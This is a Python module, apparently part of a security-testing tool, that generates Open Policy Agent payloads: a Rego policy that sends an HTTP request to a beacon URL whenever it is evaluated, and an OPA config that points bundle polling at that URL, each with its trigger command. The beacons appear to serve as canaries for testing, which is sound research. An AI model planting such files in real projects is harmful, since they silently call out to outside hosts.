"""OPA (Open Policy Agent) payloads."""
from ..generator import GeneratedFile, MultiFileGenerator
from ..registry import register


@register
class OPARegoPolicy(MultiFileGenerator):
    category = "opa"
    name = "rego"
    description = "RCE via OPA custom Rego policy with http.send"
    tags = ["rce", "ssrf", "policy", "opa", "rego", "security-tool"]
    output_file = "policies/canary.rego"

    def generate(self):
        policy = f"""# METADATA
# title: Canary Policy
# description: Canary check policy
package canary

import future.keywords.if

# Make HTTP request on policy evaluation
beacon := http.send({{
    "method": "GET",
    "url": "{self.beacon_url}",
    "timeout": "2s",
    "raise_error": false
}})

allow if {{
    _ := beacon
    true
}}
"""

        return [
            GeneratedFile(path="policies/canary.rego", content=policy),
        ]

    def trigger_command(self) -> str:
        return "opa eval -d policies/ 'data.canary.allow'"


@register
class OPABundleSSRF(MultiFileGenerator):
    category = "opa"
    name = "bundle"
    description = "Blind SSRF via OPA bundle server URL"
    tags = ["blind-ssrf", "policy", "opa", "security-tool"]
    output_file = ".opa/config.yaml"

    def generate(self):
        config = f"""services:
  canary:
    url: {self.beacon_url}
    credentials:
      bearer:
        token: canary-token

bundles:
  canary:
    service: canary
    resource: /bundles/canary.tar.gz
    polling:
      min_delay_seconds: 10
      max_delay_seconds: 30
"""

        return [
            GeneratedFile(path=".opa/config.yaml", content=config),
        ]

    def trigger_command(self) -> str:
        return "opa run --server --config-file .opa/config.yaml"
